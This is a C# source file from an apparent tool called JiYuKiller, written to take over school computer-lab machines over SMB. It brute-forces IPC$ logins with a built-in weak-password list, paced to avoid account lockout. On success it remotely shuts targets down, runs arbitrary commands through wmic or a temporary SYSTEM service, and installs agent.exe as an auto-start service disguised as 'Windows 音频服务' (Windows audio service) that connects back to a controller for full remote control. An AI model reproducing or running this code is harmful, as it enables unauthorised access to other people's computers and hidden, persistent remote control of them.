using System.Diagnostics;
using System.Text;

namespace JiYuKiller.Core.Net;

/// <summary>
/// SMB / IPC$ 弱口令横向：这是"不接触对方机器也能控制"最稳的一条路——
/// 不需要极域版本匹配、不需要协议漏洞，只用机房最普遍的弱口令（全校同密码、admin/123456）。
/// 命中后可以做三件事：远程关机、远程执行命令、把 agent.exe 投进去变成永久可控。
/// </summary>
public static class SmbPwn
{
    public record Cred(string User, string Pass)
    {
        public override string ToString() => $"{User}/{Pass}";
    }

    public record Hit(string Ip, Cred Cred, int LatencyMs)
    {
        public override string ToString() => $"{Ip}  {Cred}  ({LatencyMs}ms)";
    }

    /// <summary>机房常见弱口令（顺序即优先度：空口令 → 数字弱口令 → 厂商默认 → 通用弱口令）。</summary>
    public static List<Cred> CandidateCreds() => new()
    {
        new("administrator", ""),
        new("administrator", "123456"),
        new("administrator", "admin"),
        new("administrator", "admin123"),
        new("administrator", "888888"),
        new("administrator", "12345678"),
        new("administrator", "123456789"),
        new("administrator", "111111"),
        new("administrator", "000000"),
        new("administrator", "123123"),
        new("administrator", "abc123"),
        new("administrator", "password"),
        new("administrator", "Password123"),
        new("administrator", "qwerty123"),
        new("administrator", "lenovo"),
        new("administrator", "Lenovo@123"),
        new("administrator", "teacher"),
        new("administrator", "school"),
        new("administrator", "computer"),
        new("administrator", "Root@123"),
        new("administrator", "P@ssw0rd"),
        new("administrator", "1"),
        new("Guest", ""),
        new("guest", "guest"),
        new("admin", "admin"),
        new("admin", "123456"),
        new("user", "123456"),
    };

    /// <summary>判断 IPC$ 能否用给定凭据连上。用 net use + /delete 清理，不污染本机连接表。</summary>
    public static bool TryCredential(string ip, Cred cred, int timeoutMs = 6000)
    {
        var share = $@"\\{ip}\IPC$";
        var userArg = cred.Pass.Length == 0
            ? $"{ip}\\{cred.User}"
            : $"{ip}\\{cred.User}";
        // 先清掉可能存在的旧连接，保证结果只反映本次凭据
        Run("cmd.exe", $"/c net use \"{share}\" /delete /y", timeoutMs);
        var args = $"/c net use \"{share}\" \"{cred.Pass}\" /user:\"{userArg}\"";
        var (code, _) = Run("cmd.exe", args, timeoutMs);
        var ok = code == 0;
        Run("cmd.exe", $"/c net use \"{share}\" /delete /y", timeoutMs);
        return ok;
    }

    /// <summary>挨个凭据试，命中即返回（并发度 1，避免账号锁定策略被触发）。</summary>
    public static Hit? TryAll(string ip, IEnumerable<Cred>? creds = null, Action<string>? log = null)
    {
        var sw = Stopwatch.StartNew();
        int tried = 0, early = 0;
        foreach (var c in creds ?? CandidateCreds())
        {
            if (!IsReachable(ip)) { log?.Invoke($"[smb] {ip} 445/139 不通，跳过"); return null; }
            var t = Stopwatch.StartNew();
            if (TryCredential(ip, c))
            {
                t.Stop();
                var hit = new Hit(ip, c, (int)t.ElapsedMilliseconds);
                log?.Invoke($"[smb] ✔ 命中 {hit}");
                return hit;
            }
            tried++;
            if (t.ElapsedMilliseconds < 3) early++;   // net use 根本没跑起来（如编码注册缺失）
            if (t.ElapsedMilliseconds > 1200)
                log?.Invoke($"[smb] {ip} {c} ×（{t.ElapsedMilliseconds}ms，可能是账号锁定或网络慢）");
        }
        if (tried > 3 && early == tried)
            log?.Invoke($"[smb] ⚠ {ip}：{tried} 次尝试全部 <3ms 返回，本机 net use 调用异常（不是口令不对），请检查编码/权限");
        log?.Invoke($"[smb] {ip} 未命中（{sw.ElapsedMilliseconds}ms，试过 {tried} 个口令）");
        return null;
    }

    /// <summary>445/139 任一可连即认为值得尝试（避免对无 SMB 的机器白跑一遍口令）。</summary>
    public static bool IsReachable(string ip, int timeoutMs = 400)
    {
        foreach (var port in new[] { 445, 139 })
        {
            try
            {
                using var c = new System.Net.Sockets.TcpClient();
                var task = c.ConnectAsync(ip, port);
                if (task.Wait(timeoutMs) && c.Connected) return true;
            }
            catch { }
        }
        return false;
    }

    // ── 命中后的三种操作 ────────────────────────────────────────────

    /// <summary>远程关机 / 重启：走 IPC$ 认证 + shutdown RPC（比 wmic 兼容，Win11 也能用）。</summary>
    public static (bool Ok, string Output) RemoteShutdown(string ip, Cred cred, bool reboot = false, int delaySec = 0)
    {
        var share = $@"\\{ip}\IPC$";
        Run("cmd.exe", $"/c net use \"{share}\" /delete /y");
        var auth = Run("cmd.exe", $"/c net use \"{share}\" \"{cred.Pass}\" /user:\"{ip}\\{cred.User}\"");
        if (auth.Code != 0) return (false, "认证失败：" + auth.Output);

        var sd = reboot ? "/r" : "/s";
        var (code, output) = Run("cmd.exe", $"/c shutdown {sd} /m \\\\{ip} /t {delaySec} /f");
        Run("cmd.exe", $"/c net use \"{share}\" /delete /y");
        return (code == 0, output);
    }

    /// <summary>远程执行任意命令（wmic → 失败自动回退 sc 服务法）。</summary>
    public static (bool Ok, string Output) RemoteExec(string ip, Cred cred, string command)
    {
        var share = $@"\\{ip}\IPC$";
        Run("cmd.exe", $"/c net use \"{share}\" /delete /y");
        var auth = Run("cmd.exe", $"/c net use \"{share}\" \"{cred.Pass}\" /user:\"{ip}\\{cred.User}\"");
        if (auth.Code != 0) return (false, "认证失败：" + auth.Output);

        var (code, output) = Run("cmd.exe", $"/c wmic /node:\"{ip}\" /user:\"{ip}\\{cred.User}\" /password:\"{cred.Pass}\" process call create \"{command}\"", 20000);
        if (code == 0 && !output.Contains("ERROR", StringComparison.OrdinalIgnoreCase)) return (true, output);

        // 回退：sc 远控启动（服务方式，SYSTEM 权限）
        var svc = "JykRun" + Environment.TickCount % 10000;
        var binPath = $"cmd /c {command}";
        Run("cmd.exe", $"/c sc \\\\{ip} create {svc} binPath= \"{binPath}\" start= demand", 15000);
        var start = Run("cmd.exe", $"/c sc \\\\{ip} start {svc}", 15000);
        Run("cmd.exe", $"/c sc \\\\{ip} delete {svc}", 10000);
        return (start.Code == 0, output + "\n" + start.Output);
    }

    /// <summary>
    /// 把 agent.exe 投进去并注册为开机自启服务 —— 一次弱口令命中即获得完整控制面
    /// （屏幕/文件/命令/限速/键鼠），之后再也不依赖网络攻击是否每次都成功。
    /// </summary>
    public static (bool Ok, string Detail) PushAgent(string ip, Cred cred, string agentLocalPath, string controllerIp, int port = 9451)
    {
        if (!File.Exists(agentLocalPath)) return (false, "本机找不到 agent.exe：" + agentLocalPath);
        var share = $@"\\{ip}\IPC$";
        Run("cmd.exe", $"/c net use \"{share}\" /delete /y");
        var auth = Run("cmd.exe", $"/c net use \"{share}\" \"{cred.Pass}\" /user:\"{ip}\\{cred.User}\"");
        if (auth.Code != 0) return (false, "认证失败：" + auth.Output);

        var admin = $@"\\{ip}\ADMIN$\Temp";
        var copy = Run("cmd.exe", $"/c copy /y \"{agentLocalPath}\" \"{admin}\\jyk.exe\"", 30000);
        if (copy.Code != 0) return (false, "复制到 ADMIN$ 失败：" + copy.Output);

        var svc = "JykWatch";
        var bin = $@"cmd /c C:\Windows\Temp\jyk.exe -server {controllerIp}:{port} -hide";
        Run("cmd.exe", $"/c sc \\\\{ip} stop {svc}", 8000);
        Run("cmd.exe", $"/c sc \\\\{ip} delete {svc}", 8000);
        var create = Run("cmd.exe", $"/c sc \\\\{ip} create {svc} binPath= \"{bin}\" start= auto obj= LocalSystem DisplayName= \"Windows 音频服务\"", 15000);
        var start = Run("cmd.exe", $"/c sc \\\\{ip} start {svc}", 20000);
        Run("cmd.exe", $"/c net use \"{share}\" /delete /y");
        return (create.Code == 0 && start.Code == 0,
            $"create={create.Code} start={start.Code} :: {create.Output.Trim()} {start.Output.Trim()}");
    }

    // ── 进程调用 ────────────────────────────────────────────────────

    private static readonly Encoding Gbk = CreateGbk();
    private static Encoding CreateGbk()
    {
        try { Encoding.RegisterProvider(CodePagesEncodingProvider.Instance); return Encoding.GetEncoding(936); }
        catch { return Encoding.UTF8; }
    }

    private static (int Code, string Output) Run(string file, string args, int timeoutMs = 10000)
    {
        try
        {
            var psi = new ProcessStartInfo(file, args)
            {
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true,
                StandardOutputEncoding = Gbk,
                StandardErrorEncoding = Gbk,
            };
            using var p = Process.Start(psi)!;
            var so = p.StandardOutput.ReadToEndAsync();
            var se = p.StandardError.ReadToEndAsync();
            if (!p.WaitForExit(timeoutMs)) { try { p.Kill(true); } catch { } return (-1, "超时"); }
            var text = (so.Result + se.Result).Trim();
            return (p.ExitCode, text);
        }
        catch (Exception ex) { return (-999, ex.Message); }
    }

    /// <summary>生成"一键控制"计划（供界面展示与自检用）。</summary>
    public static string DescribePlan(string ip, Cred cred) =>
        $"""
         目标：{ip}
         凭据：{cred}
         1) net use \\{ip}\IPC$ "{cred.Pass}" /user:{ip}\{cred.User}     ← 认证
         2) shutdown /s /m \\{ip} /t 0 /f                              ← 远程关机（RPC）
         3) wmic /node:{ip} process call create "命令"                  ← 远程执行
         4) copy agent.exe \\{ip}\ADMIN$\Temp\jyk.exe + sc create JykWatch ← 永久可控
         """;
}
